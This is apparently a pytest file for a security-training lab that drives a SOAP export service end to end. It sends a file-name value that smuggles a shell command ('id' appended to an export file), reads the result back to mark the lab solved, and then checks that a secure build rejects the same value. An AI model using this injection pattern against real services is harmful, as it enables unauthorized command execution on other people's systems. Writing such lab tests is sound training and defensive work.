"""Lab 24 soap-history-export-soapaction, end to end through the NexaOps port (the gateway).

Checks that CheckHistory routes by SOAPAction, exports normally, sends the walkthrough's file name (id output
appended to an export), reads that file back with GetExport (which solves the lab), then replays the export
against the secure build and leaves the lab reset in vulnerable mode.
"""
from __future__ import annotations

from conftest import secure_then_restore

LAB = "soap-history-export-soapaction"
NS = "urn:nexaops:agent:history:v1"
PAYLOAD = 'proof.txt"; id &gt;&gt; "exports/proof.txt'


def test_lab24_soap_history_export_soapaction(api, academy):
    academy.fresh(LAB)
    wsdl = api.get("/soap/CheckHistory?wsdl", auth=False)
    assert wsdl.status_code == 200
    assert f'soapAction="{NS}/ExportHistory"' in wsdl.text and f'soapAction="{NS}/GetExport"' in wsdl.text

    def export(name, action=None):
        body = f"<t:ExportHistory><hostName>db-01</hostName><fileName>{name}</fileName></t:ExportHistory>"
        return api.soap("CheckHistory", NS, body, f"{NS}/ExportHistory" if action is None else action)

    def get(name):
        return api.soap("CheckHistory", NS, f"<t:GetExport><fileName>{name}</fileName></t:GetExport>",
                        f"{NS}/GetExport")

    made = export("db-01-today.txt")
    assert made.status_code == 200 and "<entries>28</entries>" in made.text, made.text
    got = get("db-01-today.txt")
    assert got.status_code == 200 and " ms" in got.text and "<fileName>db-01-today.txt</fileName>" in got.text
    no_action = export("x.txt", action="")
    assert no_action.status_code == 500 and "No operation is bound to SOAPAction" in no_action.text
    assert "must end in .txt or .csv" in export("report.sh").text

    exploit = export(PAYLOAD)
    assert exploit.status_code == 200, exploit.text
    assert not academy.status(LAB)["agent_solved"]          # executed, not yet served
    served = get("proof.txt")
    assert served.status_code == 200 and "uid=10001(svc-agent)" in served.text, served.text
    academy.wait_solved(LAB, 10)

    def replay():
        blocked = export(PAYLOAD)
        assert blocked.status_code == 500 and "fileName may only contain" in blocked.text
        missing = get("proof.txt")
        assert missing.status_code == 500 and "Export file not found." in missing.text

    def still_works():
        assert "<entries>28</entries>" in export("db-01-secure.csv").text
        assert " ms" in get("db-01-secure.csv").text

    secure_then_restore(academy, LAB, replay, still_works=still_works)
